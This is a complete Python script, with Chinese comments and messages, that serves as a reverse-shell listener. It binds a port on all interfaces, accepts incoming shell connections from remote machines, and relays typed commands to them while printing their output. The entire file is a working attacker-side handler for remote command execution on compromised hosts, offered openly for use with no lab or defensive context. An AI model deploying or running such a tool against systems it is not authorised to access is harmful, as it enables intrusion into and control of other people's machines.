#!/usr/bin/env python3
"""
反弹 Shell 监听端
用法: python3 listener.py <监听端口>
"""
import socket
import sys
import select
import threading

def handle_client(client_sock, addr):
    print(f"\n[+] 反弹 shell 已连接: {addr[0]}:{addr[1]}")
    print("[+] 输入命令，Ctrl+D 退出\n")

    try:
        while True:
            sys.stdout.write("$ ")
            sys.stdout.flush()
            cmd = input()
            if cmd.lower() in ['exit', 'quit']:
                client_sock.sendall(b"exit\n")
                break
            client_sock.sendall((cmd + "\n").encode('utf-8'))

            output = b''
            while True:
                ready = select.select([client_sock], [], [], 0.5)
                if ready[0]:
                    data = client_sock.recv(65536)
                    if not data:
                        break
                    output += data
                else:
                    break

            if output:
                print(output.decode('utf-8', errors='replace'), end='')

    except EOFError:
        pass
    except Exception as e:
        print(f"\n[-] 错误: {e}")
    finally:
        client_sock.close()
        print(f"\n[-] 连接断开: {addr[0]}:{addr[1]}")

def main():
    if len(sys.argv) < 2:
        print("用法: python3 listener.py <监听端口>")
        print("示例: python3 listener.py 4444")
        sys.exit(1)

    port = int(sys.argv[1])

    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind(('0.0.0.0', port))
    server.listen(5)

    print(f"[*] 监听 0.0.0.0:{port} ...")
    print(f"[*] 等待反弹连接...")

    try:
        while True:
            client_sock, addr = server.accept()
            t = threading.Thread(target=handle_client, args=(client_sock, addr))
            t.daemon = True
            t.start()
    except KeyboardInterrupt:
        print("\n[*] 退出")
    finally:
        server.close()

if __name__ == '__main__':
    main()